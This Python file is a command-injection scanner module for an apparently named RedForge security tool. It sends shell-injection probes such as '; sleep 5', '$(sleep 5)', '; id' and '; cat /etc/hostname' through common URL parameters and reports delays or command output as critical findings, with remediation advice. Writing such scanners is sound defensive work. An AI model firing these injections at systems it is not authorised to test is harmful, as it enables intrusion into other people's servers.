"""
RedForge — Command Injection Module
Tests for OS command injection via common parameters using time-based detection.
OWASP A03:2021 — Injection
"""

import time
from backend.core.plugin_loader import BaseModule


class CommandInjectionModule(BaseModule):
    MODULE_NAME = "command_injection"
    MODULE_CATEGORY = "Injection"
    MODULE_DESCRIPTION = "Tests for OS command injection via time-based and output-based detection"
    OWASP_MAPPING = "A03:2021 Injection"
    DEFAULT_SEVERITY = "critical"

    # Time-based payloads (expect delay if vulnerable)
    TIME_PAYLOADS = [
        ("; sleep 5", 5, "Semicolon injection (Linux)"),
        ("| sleep 5", 5, "Pipe injection (Linux)"),
        ("& sleep 5", 5, "Ampersand injection (Linux)"),
        ("$(sleep 5)", 5, "Command substitution"),
        ("`sleep 5`", 5, "Backtick injection"),
        ("| timeout /t 5 /nobreak", 5, "Pipe injection (Windows)"),
        ("; ping -c 5 127.0.0.1", 4, "Ping-based delay (Linux)"),
    ]

    # Output-based payloads (check response for known output)
    OUTPUT_PAYLOADS = [
        ("; id", "uid=", "Linux id command"),
        ("| whoami", "", "Linux/Windows whoami"),  # Response varies
        ("; cat /etc/hostname", "", "Linux hostname read"),
        ("| type C:\\Windows\\System32\\drivers\\etc\\hosts", "localhost", "Windows hosts file"),
    ]

    INJECT_PARAMS = ["cmd", "exec", "command", "ping", "query", "ip", "host",
                     "hostname", "target", "url", "filename", "dir", "search"]

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting command injection scan against {target_url}")

        base = target_url.rstrip("/")
        total = len(self.INJECT_PARAMS) * (len(self.TIME_PAYLOADS) + len(self.OUTPUT_PAYLOADS))
        completed = 0

        for param in self.INJECT_PARAMS:
            # Time-based detection
            for payload, expected_delay, desc in self.TIME_PAYLOADS:
                try:
                    test_url = f"{base}?{param}={payload}"
                    start = time.monotonic()
                    response = await self.request_engine.get(test_url)
                    elapsed = time.monotonic() - start

                    # If response took significantly longer than expected
                    if elapsed >= expected_delay - 1 and response:
                        # Verify with a baseline request
                        baseline_start = time.monotonic()
                        await self.request_engine.get(f"{base}?{param}=test")
                        baseline_elapsed = time.monotonic() - baseline_start

                        if elapsed > baseline_elapsed + expected_delay - 1:
                            self.add_finding(
                                title=f"OS Command Injection via '{param}' ({desc})",
                                description=(
                                    f"Time-based command injection detected in parameter '{param}'. "
                                    f"The payload '{payload}' caused a {elapsed:.1f}s delay "
                                    f"(baseline: {baseline_elapsed:.1f}s). This confirms the server "
                                    f"is executing OS commands from user input."
                                ),
                                severity="critical",
                                evidence={
                                    "url": test_url,
                                    "parameter": param,
                                    "payload": payload,
                                    "elapsed_seconds": round(elapsed, 2),
                                    "baseline_seconds": round(baseline_elapsed, 2),
                                },
                                remediation=(
                                    "Never pass user input to system commands. Use language-native APIs "
                                    "instead of shell commands. If unavoidable, use strict allowlists and "
                                    "parameterized APIs. Implement input validation rejecting shell metacharacters."
                                ),
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            )
                except Exception:
                    pass

                completed += 1
                self.update_progress(completed / total)

            # Output-based detection
            for payload, indicator, desc in self.OUTPUT_PAYLOADS:
                try:
                    test_url = f"{base}?{param}={payload}"
                    response = await self.request_engine.get(test_url)

                    if response and response.status_code == 200 and indicator:
                        if indicator in response.text:
                            self.add_finding(
                                title=f"OS Command Injection via '{param}' ({desc})",
                                description=(
                                    f"Output-based command injection detected. The payload '{payload}' "
                                    f"produced recognizable command output containing '{indicator}'."
                                ),
                                severity="critical",
                                evidence={
                                    "url": test_url, "parameter": param,
                                    "payload": payload, "output_snippet": response.text[:500],
                                },
                                remediation="Eliminate all OS command execution from user-influenced code paths.",
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            )
                except Exception:
                    pass

                completed += 1
                self.update_progress(completed / total)

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"Command injection scan complete — {len(self.findings)} findings")
        return self.findings
